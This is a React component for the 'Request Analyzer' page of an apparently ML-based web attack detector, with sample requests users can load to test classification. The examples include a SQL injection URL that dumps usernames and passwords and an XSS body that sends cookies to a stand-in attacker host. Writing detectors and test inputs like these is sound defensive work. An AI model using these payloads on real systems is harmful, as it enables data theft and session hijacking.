import React, { useState } from "react";
import { attackAPI } from "../api";
import { RiskBadge, AttackTypeBadge, StatusBadge } from "../components/UI";

const EXAMPLE_PAYLOADS = {
  sql_injection: {
    url: "/api/users?id=1 OR 1=1 UNION SELECT username,password FROM users--",
    method: "GET",
    body: "",
    label: "SQL Injection",
    icon: "💉",
  },
  xss: {
    url: "/search",
    method: "POST",
    body: "q=<script>document.location='https://attacker.com?c='+document.cookie</script>",
    label: "XSS",
    icon: "📜",
  },
  safe: {
    url: "/api/products?category=electronics&page=1&sort=price_asc",
    method: "GET",
    body: "",
    label: "Safe Request",
    icon: "✅",
  },
  safe_post: {
    url: "/api/comments",
    method: "POST",
    body: "text=This+is+a+great+article!&rating=5",
    label: "Safe POST",
    icon: "📝",
  },
};

function ConfidenceBar({ value, color }) {
  const pct = (value * 100).toFixed(1);
  const barColor = { red: "bg-red-500", green: "bg-green-500", amber: "bg-amber-500", violet: "bg-violet-500" }[color] || "bg-indigo-500";
  return (
    <div>
      <div className="flex justify-between text-xs text-gray-400 mb-1">
        <span>Confidence</span><span className="font-bold">{pct}%</span>
      </div>
      <div className="bg-gray-800 rounded-full h-2">
        <div className={`${barColor} h-2 rounded-full transition-all duration-700`} style={{ width: `${pct}%` }} />
      </div>
    </div>
  );
}

export default function Analyze({ addToast }) {
  const [form, setForm] = useState({ url: "", method: "GET", body: "", ip: "", headers: "" });
  const [result, setResult] = useState(null);
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState("");

  const loadExample = (key) => {
    const ex = EXAMPLE_PAYLOADS[key];
    if (ex) setForm((f) => ({ ...f, url: ex.url, method: ex.method, body: ex.body }));
  };

  const handleSubmit = async (e) => {
    e.preventDefault();
    setError("");
    setResult(null);
    if (!form.url.trim()) { setError("URL is required"); return; }
    setLoading(true);
    try {
      let headers = {};
      if (form.headers.trim()) {
        try { headers = JSON.parse(form.headers); } catch { setError("Headers must be valid JSON"); setLoading(false); return; }
      }
      const res = await attackAPI.analyze({
        url: form.url,
        method: form.method,
        body: form.body,
        ip: form.ip || undefined,
        headers,
      });
      setResult(res.data);
    } catch (err) {
      setError(err.response?.data?.error || "Analysis failed — is the backend running?");
    } finally {
      setLoading(false);
    }
  };

  const r = result?.result;
  const riskColor = { low: "green", medium: "amber", high: "red", critical: "violet" }[r?.risk_level] || "indigo";

  return (
    <div className="max-w-4xl mx-auto space-y-6">
      {/* Header */}
      <div>
        <h1 className="text-xl font-bold text-white">Request Analyzer</h1>
        <p className="text-gray-500 text-sm mt-0.5">Submit any HTTP request for real-time ML-based attack detection</p>
      </div>

      {/* Quick Examples */}
      <div className="flex flex-wrap gap-2">
        <span className="text-gray-500 text-xs py-2">Quick examples:</span>
        {Object.entries(EXAMPLE_PAYLOADS).map(([key, ex]) => (
          <button key={key} onClick={() => loadExample(key)}
            className="flex items-center gap-1.5 px-3 py-1.5 bg-gray-800/80 hover:bg-gray-700 border border-gray-700 rounded-lg text-gray-300 text-xs transition">
            <span>{ex.icon}</span>{ex.label}
          </button>
        ))}
      </div>

      <div className="grid grid-cols-1 lg:grid-cols-2 gap-6">
        {/* Form */}
        <div className="bg-gray-900/60 border border-gray-800 rounded-2xl p-6">
          <h2 className="text-white font-semibold mb-4 flex items-center gap-2">
            <span className="text-base">🔍</span> Request Details
          </h2>
          <form onSubmit={handleSubmit} className="space-y-4">
            {error && (
              <div className="bg-red-500/10 border border-red-500/30 rounded-lg px-4 py-3 text-red-400 text-sm">{error}</div>
            )}

            <div className="flex gap-3">
              <div className="w-28">
                <label className="block text-xs text-gray-500 mb-1.5">Method</label>
                <select value={form.method} onChange={(e) => setForm({ ...form, method: e.target.value })}
                  className="w-full bg-gray-800/60 border border-gray-700 rounded-lg px-3 py-2.5 text-white text-sm focus:outline-none focus:border-indigo-500 transition">
                  {["GET", "POST", "PUT", "PATCH", "DELETE"].map((m) => (
                    <option key={m} value={m}>{m}</option>
                  ))}
                </select>
              </div>
              <div className="flex-1">
                <label className="block text-xs text-gray-500 mb-1.5">URL / Path *</label>
                <input type="text" required value={form.url}
                  onChange={(e) => setForm({ ...form, url: e.target.value })}
                  placeholder="/api/users?id=1"
                  className="w-full bg-gray-800/60 border border-gray-700 rounded-lg px-3 py-2.5 text-white font-mono text-sm placeholder-gray-600 focus:outline-none focus:border-indigo-500 transition" />
              </div>
            </div>

            <div>
              <label className="block text-xs text-gray-500 mb-1.5">Request Body</label>
              <textarea rows={3} value={form.body}
                onChange={(e) => setForm({ ...form, body: e.target.value })}
                placeholder="key=value or JSON..."
                className="w-full bg-gray-800/60 border border-gray-700 rounded-lg px-3 py-2.5 text-white font-mono text-sm placeholder-gray-600 focus:outline-none focus:border-indigo-500 transition resize-none" />
            </div>

            <div>
              <label className="block text-xs text-gray-500 mb-1.5">Headers (JSON)</label>
              <textarea rows={2} value={form.headers}
                onChange={(e) => setForm({ ...form, headers: e.target.value })}
                placeholder='{"X-Custom": "value"}'
                className="w-full bg-gray-800/60 border border-gray-700 rounded-lg px-3 py-2.5 text-white font-mono text-sm placeholder-gray-600 focus:outline-none focus:border-indigo-500 transition resize-none" />
            </div>

            <div>
              <label className="block text-xs text-gray-500 mb-1.5">Source IP (optional)</label>
              <input type="text" value={form.ip}
                onChange={(e) => setForm({ ...form, ip: e.target.value })}
                placeholder="192.168.1.100"
                className="w-full bg-gray-800/60 border border-gray-700 rounded-lg px-3 py-2.5 text-white font-mono text-sm placeholder-gray-600 focus:outline-none focus:border-indigo-500 transition" />
            </div>

            <button type="submit" disabled={loading}
              className="w-full bg-indigo-600 hover:bg-indigo-500 disabled:opacity-50 disabled:cursor-not-allowed text-white font-semibold py-3 rounded-xl transition-all flex items-center justify-center gap-2">
              {loading ? (
                <><svg className="animate-spin w-4 h-4" fill="none" viewBox="0 0 24 24">
                  <circle className="opacity-25" cx="12" cy="12" r="10" stroke="currentColor" strokeWidth="4" />
                  <path className="opacity-75" fill="currentColor" d="M4 12a8 8 0 018-8V0C5.373 0 0 5.373 0 12h4z" />
                </svg>Analyzing...</>
              ) : <><span>🔍</span> Analyze Request</>}
            </button>
          </form>
        </div>

        {/* Result Panel */}
        <div className="bg-gray-900/60 border border-gray-800 rounded-2xl p-6">
          <h2 className="text-white font-semibold mb-4 flex items-center gap-2">
            <span className="text-base">🤖</span> ML Prediction Result
          </h2>

          {!result && !loading && (
            <div className="h-full flex flex-col items-center justify-center text-gray-600 py-16">
              <span className="text-5xl mb-4">🛡️</span>
              <p className="text-sm">Submit a request to see ML analysis</p>
            </div>
          )}

          {loading && (
            <div className="h-full flex flex-col items-center justify-center py-16 gap-4">
              <svg className="animate-spin w-10 h-10 text-indigo-500" fill="none" viewBox="0 0 24 24">
                <circle className="opacity-25" cx="12" cy="12" r="10" stroke="currentColor" strokeWidth="4" />
                <path className="opacity-75" fill="currentColor" d="M4 12a8 8 0 018-8V0C5.373 0 0 5.373 0 12h4z" />
              </svg>
              <p className="text-gray-500 text-sm">Running ML inference...</p>
            </div>
          )}

          {r && (
            <div className="space-y-5">
              {/* Verdict Banner */}
              <div className={`flex items-center gap-4 p-4 rounded-xl border ${r.is_attack
                ? "bg-red-500/10 border-red-500/30"
                : "bg-green-500/10 border-green-500/30"
              }`}>
                <span className="text-4xl">{r.is_attack ? "🚨" : "✅"}</span>
                <div>
                  <p className={`text-lg font-bold ${r.is_attack ? "text-red-300" : "text-green-300"}`}>
                    {r.is_attack ? "ATTACK DETECTED" : "REQUEST IS SAFE"}
                  </p>
                  <p className="text-sm text-gray-400 mt-0.5">
                    Action: <span className="font-semibold text-white">{result.action?.toUpperCase()}</span>
                  </p>
                </div>
              </div>

              {/* Metrics grid */}
              <div className="grid grid-cols-2 gap-3">
                {[
                  { label: "Attack Type", value: <AttackTypeBadge type={r.attack_type} /> },
                  { label: "Risk Level", value: <RiskBadge level={r.risk_level} /> },
                  { label: "Risk Score", value: <span className="text-white font-bold">{r.risk_score}/100</span> },
                  { label: "Status", value: <StatusBadge isAttack={r.is_attack} /> },
                ].map(({ label, value }) => (
                  <div key={label} className="bg-gray-800/40 rounded-xl p-3">
                    <p className="text-gray-500 text-xs mb-1">{label}</p>
                    {value}
                  </div>
                ))}
              </div>

              {/* Confidence bar */}
              <div className="bg-gray-800/40 rounded-xl p-4">
                <ConfidenceBar value={r.confidence} color={riskColor} />
              </div>

              {/* Probabilities */}
              <div className="bg-gray-800/40 rounded-xl p-4 space-y-2">
                <p className="text-gray-400 text-xs font-medium mb-3">Model Probabilities</p>
                {[
                  { label: "Safe", prob: r.details?.probabilities?.safe, color: "bg-green-500" },
                  { label: "Attack", prob: r.details?.probabilities?.attack, color: "bg-red-500" },
                ].map(({ label, prob, color }) => (
                  <div key={label}>
                    <div className="flex justify-between text-xs text-gray-400 mb-1">
                      <span>{label}</span><span>{(prob * 100).toFixed(2)}%</span>
                    </div>
                    <div className="bg-gray-700 rounded-full h-1.5">
                      <div className={`${color} h-1.5 rounded-full transition-all duration-500`}
                        style={{ width: `${prob * 100}%` }} />
                    </div>
                  </div>
                ))}
              </div>

              {/* Log ID */}
              <p className="text-xs text-gray-600">Log ID: <span className="font-mono">{result.logId}</span></p>
            </div>
          )}
        </div>
      </div>
    </div>
  );
}
